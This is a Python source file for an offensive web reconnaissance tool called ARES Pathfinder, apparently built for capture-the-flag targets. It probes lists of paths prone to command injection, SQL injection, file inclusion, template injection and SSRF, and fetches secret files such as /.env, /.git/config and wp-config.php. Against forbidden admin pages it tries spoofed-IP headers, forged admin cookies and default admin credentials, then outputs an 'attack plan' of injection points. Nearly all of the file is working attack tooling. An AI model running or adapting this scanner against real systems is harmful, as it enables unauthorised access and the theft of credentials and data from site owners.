"""ARES Pathfinder — Smart endpoint discovery + targeted payload routing.

Not a wordlist scanner. A behavioral discovery engine that:
1. Crawls the target and fingerprints the tech stack
2. Discovers real endpoints and their parameters
3. Classifies each endpoint by vulnerability type
4. Routes the right exploit payloads at the right params

Designed to be compact and fast — finds the door, then kicks it in.
"""

from __future__ import annotations
import json
import re
import time
import urllib.error
import urllib.parse
import urllib.request
from dataclasses import dataclass, field
from typing import Optional


# ═══════════════════════════════════════════════════════════════
#  KNOWN VULNERABLE PATH PATTERNS — compact, high-signal
#  Organized by what they do, not alphabetically
# ═══════════════════════════════════════════════════════════════

# CMDi-likely endpoints (execute system commands)
CMDI_PATHS = [
    ('/ping.php', ['host', 'ip', 'target', 'addr', 'address']),
    ('/ping', ['host', 'ip', 'target']),
    ('/diag', ['cmd', 'command', 'host', 'ip']),
    ('/diagnostic', ['cmd', 'host', 'ip', 'test']),
    ('/nslookup', ['host', 'domain', 'target']),
    ('/traceroute', ['host', 'ip', 'target']),
    ('/dns', ['domain', 'host', 'name', 'lookup']),
    ('/network', ['cmd', 'action', 'host']),
    ('/tools', ['cmd', 'action', 'host', 'command']),
    ('/exec', ['cmd', 'command', 'c']),
    ('/run', ['cmd', 'command', 'c']),
    ('/shell', ['cmd', 'command', 'c']),
    ('/cgi-bin/ping.cgi', ['ip', 'host']),
    ('/cgi-bin/shell.cgi', ['cmd']),
    ('/debug', ['cmd', 'command', 'exec', 'eval']),
    ('/console', ['cmd', 'command']),
    ('/terminal', ['cmd', 'command']),
    ('/api/exec', ['cmd', 'command']),
    ('/api/run', ['cmd', 'command']),
    ('/api/system', ['cmd', 'command', 'action']),
    ('/manage', ['cmd', 'action']),
    ('/internal/diag', ['cmd', 'host']),
]

# SQLi-likely endpoints (database queries)
SQLI_PATHS = [
    ('/search', ['q', 'query', 'term', 'keyword', 'search', 's']),
    ('/search.php', ['q', 'query', 'term', 'keyword', 'search']),
    ('/products', ['id', 'cat', 'category', 'sort', 'order']),
    ('/product', ['id', 'pid', 'item']),
    ('/item', ['id', 'item_id']),
    ('/user', ['id', 'uid', 'user_id']),
    ('/users', ['id', 'sort', 'order', 'filter']),
    ('/profile', ['id', 'uid', 'user']),
    ('/news', ['id', 'article', 'post_id']),
    ('/article', ['id', 'article_id']),
    ('/blog', ['id', 'post', 'page']),
    ('/page', ['id', 'page_id']),
    ('/category', ['id', 'cat', 'cat_id']),
    ('/comment', ['id', 'post_id']),
    ('/order', ['id', 'order_id']),
    ('/api/data', ['id', 'filter', 'query', 'sort']),
    ('/api/users', ['id', 'filter', 'search']),
    ('/api/v1/search', ['q', 'query']),
    ('/login', ['username', 'user', 'email']),
    ('/login.php', ['username', 'user', 'email']),
    ('/signin', ['username', 'email']),
    ('/authenticate', ['username', 'user']),
]

# LFI-likely endpoints (file inclusion/read)
LFI_PATHS = [
    ('/api/data.php', ['file', 'path', 'page', 'doc', 'action']),
    ('/read', ['file', 'path', 'name']),
    ('/file', ['name', 'path', 'file', 'download']),
    ('/download', ['file', 'path', 'name', 'f']),
    ('/view', ['file', 'page', 'path', 'doc']),
    ('/page', ['file', 'page', 'p', 'include']),
    ('/include', ['file', 'page', 'path']),
    ('/load', ['file', 'page', 'module']),
    ('/template', ['name', 'file', 'tpl']),
    ('/static', ['file', 'path']),
    ('/display', ['file', 'page', 'image']),
    ('/gallery', ['image', 'file', 'photo']),
    ('/lang', ['file', 'lang', 'locale']),
    ('/index.php', ['page', 'file', 'include', 'lang']),
]

# SSTI-likely endpoints (template injection)
SSTI_PATHS = [
    ('/profile', ['name', 'user', 'msg', 'message', 'theme', 'template']),
    ('/profile.php', ['name', 'user', 'msg', 'message', 'theme']),
    ('/render', ['template', 'name', 'tpl', 'content', 'text']),
    ('/template', ['name', 'tpl', 'content']),
    ('/preview', ['content', 'text', 'body', 'template']),
    ('/greet', ['name', 'user']),
    ('/welcome', ['name', 'user']),
    ('/email', ['template', 'body', 'subject']),
    ('/generate', ['template', 'content', 'text']),
    ('/api/render', ['name', 'template', 'content']),
    ('/format', ['text', 'input', 'data']),
]

# SSRF-likely endpoints (server-side request)
SSRF_PATHS = [
    ('/api/data.php', ['url', 'action']),
    ('/proxy', ['url', 'target', 'dest']),
    ('/fetch', ['url', 'target', 'link']),
    ('/api/proxy', ['url', 'target']),
    ('/api/fetch', ['url', 'link']),
    ('/webhook', ['url', 'callback']),
    ('/callback', ['url', 'target']),
    ('/redirect', ['url', 'to', 'next']),
    ('/share', ['url', 'link']),
    ('/preview', ['url', 'link']),
    ('/screenshot', ['url', 'target']),
    ('/check', ['url', 'host']),
    ('/import', ['url', 'file', 'source']),
    ('/feed', ['url', 'source']),
    ('/curl', ['url']),
]

# Upload endpoints
UPLOAD_PATHS = [
    ('/upload', []),
    ('/upload.php', []),
    ('/api/upload', []),
    ('/filemanager', []),
    ('/files/upload', []),
    ('/media/upload', []),
    ('/images/upload', []),
    ('/avatar', []),
    ('/import', []),
]

# Admin/auth bypass endpoints
ADMIN_PATHS = [
    ('/admin', ['cmd', 'action', 'command']),
    ('/admin/', ['cmd', 'action', 'command']),
    ('/admin/index.php', ['cmd', 'action']),
    ('/administrator', ['cmd', 'action']),
    ('/manager', ['cmd', 'action']),
    ('/dashboard', ['cmd', 'action']),
    ('/panel', ['cmd', 'action']),
    ('/control', ['cmd', 'action']),
    ('/wp-admin/', []),
    ('/wp-admin/admin-ajax.php', ['action']),
    ('/phpmyadmin/', []),
    ('/api/admin', ['action', 'cmd']),
    ('/internal', ['action', 'cmd']),
    ('/debug/console', ['cmd']),
]

# Auth bypass headers to try on every admin endpoint
AUTH_BYPASS_HEADERS = [
    {'X-Forwarded-For': '127.0.0.1'},
    {'X-Real-IP': '127.0.0.1'},
    {'X-Originating-IP': '127.0.0.1'},
    {'X-Remote-IP': '127.0.0.1'},
    {'X-Remote-Addr': '127.0.0.1'},
    {'X-Custom-IP-Authorization': '127.0.0.1'},
    {'X-Role': 'admin'},
    {'X-Role': 'superadmin'},
    {'Cookie': 'admin=1; admin_bypass=1; role=admin; is_admin=true'},
    {'X-Admin-Token': 'admin'},
    {'Authorization': 'Basic YWRtaW46YWRtaW4='},
]

# Common hidden/debug endpoints
HIDDEN_PATHS = [
    '/.env', '/.git/config', '/.git/HEAD', '/robots.txt', '/sitemap.xml',
    '/.htaccess', '/wp-config.php', '/config.php', '/configuration.php',
    '/web.config', '/server-status', '/server-info',
    '/phpinfo.php', '/info.php', '/test.php', '/debug.php',
    '/.well-known/security.txt', '/crossdomain.xml',
    '/api/swagger.json', '/api/docs', '/api/v1', '/api/v2',
    '/actuator', '/actuator/health', '/actuator/env',
    '/graphql', '/graphiql',
    '/flag.txt', '/flag', '/flag.php',
    '/backup/', '/backups/', '/old/', '/test/', '/dev/',
    '/config/', '/conf/', '/data/', '/db/',
    '/.DS_Store', '/WEB-INF/web.xml',
]


@dataclass
class Endpoint:
    path: str
    status: int
    params: list[str] = field(default_factory=list)
    vuln_class: str = ''
    body_preview: str = ''
    headers: dict = field(default_factory=dict)
    discovered_params: list[str] = field(default_factory=list)
    findings: list[str] = field(default_factory=list)

    def all_params(self):
        return list(set(self.params + self.discovered_params))


@dataclass
class AttackSurface:
    target: str
    tech_stack: dict = field(default_factory=dict)
    endpoints: list[Endpoint] = field(default_factory=list)
    hidden_files: list[dict] = field(default_factory=list)
    admin_bypasses: list[dict] = field(default_factory=list)
    flags: list[str] = field(default_factory=list)
    scan_time: float = 0


def _get(url, headers=None, timeout=5):
    """HTTP GET with error handling."""
    try:
        h = {'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'}
        if headers:
            h.update(headers)
        req = urllib.request.Request(url, headers=h)
        with urllib.request.urlopen(req, timeout=timeout) as r:
            body = r.read().decode('utf-8', errors='replace')
            resp_headers = dict(r.headers)
            return r.status, body, resp_headers
    except urllib.error.HTTPError as e:
        body = e.read().decode('utf-8', errors='replace') if e.fp else ''
        return e.code, body, dict(e.headers) if hasattr(e, 'headers') else {}
    except:
        return 0, '', {}


def _post(url, data, headers=None, timeout=5):
    """HTTP POST."""
    try:
        h = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Content-Type': 'application/x-www-form-urlencoded',
        }
        if headers:
            h.update(headers)
        body = urllib.parse.urlencode(data).encode()
        req = urllib.request.Request(url, data=body, headers=h)
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode('utf-8', errors='replace'), dict(r.headers)
    except urllib.error.HTTPError as e:
        body = e.read().decode('utf-8', errors='replace') if e.fp else ''
        return e.code, body, {}
    except:
        return 0, '', {}


def fingerprint(target: str) -> dict:
    """Fingerprint the tech stack from headers and response body."""
    status, body, headers = _get(target + '/')
    stack = {
        'server': headers.get('Server', 'unknown'),
        'powered_by': headers.get('X-Powered-By', ''),
        'php': 'php' in headers.get('X-Powered-By', '').lower() or '.php' in body.lower(),
        'asp': 'asp.net' in headers.get('X-Powered-By', '').lower(),
        'java': 'java' in headers.get('Server', '').lower() or 'tomcat' in headers.get('Server', '').lower(),
        'node': 'express' in headers.get('X-Powered-By', '').lower(),
        'python': 'python' in headers.get('Server', '').lower() or 'werkzeug' in headers.get('Server', '').lower() or 'gunicorn' in headers.get('Server', '').lower(),
        'wordpress': 'wp-content' in body or 'wp-includes' in body,
        'jinja': '{%' in body or '{{' in body,
        'apache': 'apache' in headers.get('Server', '').lower(),
        'nginx': 'nginx' in headers.get('Server', '').lower(),
    }
    return stack


def discover_params_from_html(body: str) -> list[str]:
    """Extract parameter names from HTML forms, links, and JS."""
    params = set()
    # Form inputs
    for m in re.finditer(r'name=["\']([a-zA-Z_][a-zA-Z0-9_]*)["\']', body):
        params.add(m.group(1))
    # URL params in links
    for m in re.finditer(r'[?&]([a-zA-Z_][a-zA-Z0-9_]*)=', body):
        params.add(m.group(1))
    # JS variable assignments that look like API params
    for m in re.finditer(r'["\']([a-zA-Z_]{2,20})["\']\s*:', body):
        if m.group(1).lower() in ('cmd', 'command', 'query', 'file', 'path', 'url',
                                    'action', 'id', 'user', 'name', 'template',
                                    'page', 'host', 'target', 'input', 'data',
                                    'search', 'q', 'callback', 'redirect'):
            params.add(m.group(1))
    return list(params)


def discover_paths_from_html(body: str) -> list[str]:
    """Extract internal paths from HTML."""
    paths = set()
    for m in re.finditer(r'(?:href|action|src)=["\'](/[^"\'#?]+)', body):
        p = m.group(1)
        if not p.endswith(('.css', '.js', '.png', '.jpg', '.gif', '.ico', '.svg', '.woff', '.ttf')):
            paths.add(p)
    for m in re.finditer(r'(?:fetch|axios\.get|XMLHttpRequest)\s*\(\s*["\'](/[^"\']+)', body):
        paths.add(m.group(1))
    return list(paths)


def scan(target: str, timeout: int = 5) -> AttackSurface:
    """Full attack surface discovery."""
    target = target.rstrip('/')
    surface = AttackSurface(target=target)
    start = time.time()

    # Phase 1: Fingerprint
    surface.tech_stack = fingerprint(target)

    # Phase 2: Crawl homepage for paths and params
    status, body, _ = _get(target + '/')
    crawled_paths = discover_paths_from_html(body)
    crawled_params = discover_params_from_html(body)

    # Phase 3: Probe known vulnerable paths
    all_path_sets = [
        ('cmdi', CMDI_PATHS),
        ('sqli', SQLI_PATHS),
        ('lfi', LFI_PATHS),
        ('ssti', SSTI_PATHS),
        ('ssrf', SSRF_PATHS),
        ('admin', ADMIN_PATHS),
    ]

    for vuln_class, path_set in all_path_sets:
        for path, params in path_set:
            url = target + path
            status, body, headers = _get(url, timeout=timeout)
            if status in (200, 301, 302, 403, 405, 500):
                ep = Endpoint(
                    path=path, status=status, params=params,
                    vuln_class=vuln_class,
                    body_preview=body[:200],
                    headers=headers,
                )
                ep.discovered_params = discover_params_from_html(body)
                surface.endpoints.append(ep)

    # Add crawled paths that aren't already discovered
    known = {ep.path for ep in surface.endpoints}
    for path in crawled_paths:
        if path not in known:
            status, body, headers = _get(target + path, timeout=timeout)
            if status in (200, 301, 302, 403, 500):
                ep = Endpoint(
                    path=path, status=status,
                    params=discover_params_from_html(body),
                    vuln_class='unknown',
                    body_preview=body[:200],
                )
                surface.endpoints.append(ep)

    # Phase 4: Check hidden/debug paths
    for path in HIDDEN_PATHS:
        status, body, _ = _get(target + path, timeout=3)
        if status == 200 and len(body) > 10:
            surface.hidden_files.append({
                'path': path, 'status': status, 'size': len(body),
                'preview': body[:100],
            })
            # Check for flags
            for m in re.finditer(r'(?:CTF|FLAG|flag|ctf)\{[^}]+\}', body):
                surface.flags.append(m.group(0))

    # Phase 5: Try admin auth bypasses
    admin_eps = [ep for ep in surface.endpoints if ep.vuln_class == 'admin']
    for ep in admin_eps:
        if ep.status == 403:
            for bypass_headers in AUTH_BYPASS_HEADERS:
                status, body, _ = _get(target + ep.path, headers=bypass_headers, timeout=timeout)
                if status == 200:
                    surface.admin_bypasses.append({
                        'path': ep.path, 'headers': bypass_headers,
                        'body_preview': body[:200],
                    })
                    for m in re.finditer(r'(?:CTF|FLAG|flag|ctf)\{[^}]+\}', body):
                        surface.flags.append(m.group(0))
                    break

    surface.scan_time = time.time() - start
    return surface


def classify_and_route(surface: AttackSurface) -> list[dict]:
    """Build a targeted attack plan from the discovered surface.

    Returns a list of {endpoint, param, vuln_class, payloads_to_try} dicts
    that tell the exploit tester exactly where to aim.
    """
    plan = []

    for ep in surface.endpoints:
        if ep.status not in (200, 301, 302, 500):
            continue

        for param in ep.all_params():
            entry = {
                'path': ep.path,
                'param': param,
                'vuln_class': ep.vuln_class,
                'status': ep.status,
            }
            plan.append(entry)

    # Deduplicate
    seen = set()
    unique = []
    for p in plan:
        key = (p['path'], p['param'], p['vuln_class'])
        if key not in seen:
            seen.add(key)
            unique.append(p)

    return unique


def print_surface(surface: AttackSurface):
    """Print a human-readable attack surface report."""
    print(f'\n{"="*60}')
    print(f'  ARES PATHFINDER — ATTACK SURFACE REPORT')
    print(f'{"="*60}')
    print(f'  Target: {surface.target}')
    print(f'  Scan time: {surface.scan_time:.1f}s')
    print()

    # Tech stack
    stack = surface.tech_stack
    active = [k for k, v in stack.items() if v and v is not True and k not in ('php','asp','java','node','python','wordpress','jinja','apache','nginx')]
    techs = [k for k, v in stack.items() if v is True]
    print(f'  Tech stack: {", ".join(techs) if techs else "unknown"}')
    if stack.get('server'):
        print(f'  Server: {stack["server"]}')
    if stack.get('powered_by'):
        print(f'  Powered by: {stack["powered_by"]}')
    print()

    # Endpoints by vuln class
    by_class = {}
    for ep in surface.endpoints:
        by_class.setdefault(ep.vuln_class, []).append(ep)

    for vc, eps in sorted(by_class.items()):
        print(f'  [{vc.upper()}] {len(eps)} endpoints:')
        for ep in eps[:10]:
            params = ', '.join(ep.all_params()[:5])
            print(f'    [{ep.status}] {ep.path} → params: {params}')
        if len(eps) > 10:
            print(f'    ... and {len(eps)-10} more')
        print()

    # Hidden files
    if surface.hidden_files:
        print(f'  HIDDEN FILES FOUND: {len(surface.hidden_files)}')
        for f in surface.hidden_files[:10]:
            print(f'    [{f["status"]}] {f["path"]} ({f["size"]}b)')
        print()

    # Admin bypasses
    if surface.admin_bypasses:
        print(f'  ADMIN BYPASSES: {len(surface.admin_bypasses)}')
        for b in surface.admin_bypasses:
            hdr = list(b['headers'].keys())[0]
            print(f'    {b["path"]} via {hdr}: {b["headers"][hdr]}')
        print()

    # Flags
    if surface.flags:
        print(f'  FLAGS CAPTURED:')
        for f in set(surface.flags):
            print(f'    {f}')
        print()

    # Attack plan
    plan = classify_and_route(surface)
    print(f'  ATTACK PLAN: {len(plan)} targeted injection points')
    for p in plan[:20]:
        print(f'    {p["vuln_class"]:8s} → {p["path"]}?{p["param"]}=')
    if len(plan) > 20:
        print(f'    ... and {len(plan)-20} more')
    print(f'{"="*60}')

    return plan


# ═══════════════════════════════════════════════════════════════
#  CLI
# ═══════════════════════════════════════════════════════════════

if __name__ == '__main__':
    import sys
    target = sys.argv[1] if len(sys.argv) > 1 else 'http://localhost:9090'
    surface = scan(target)
    plan = print_surface(surface)
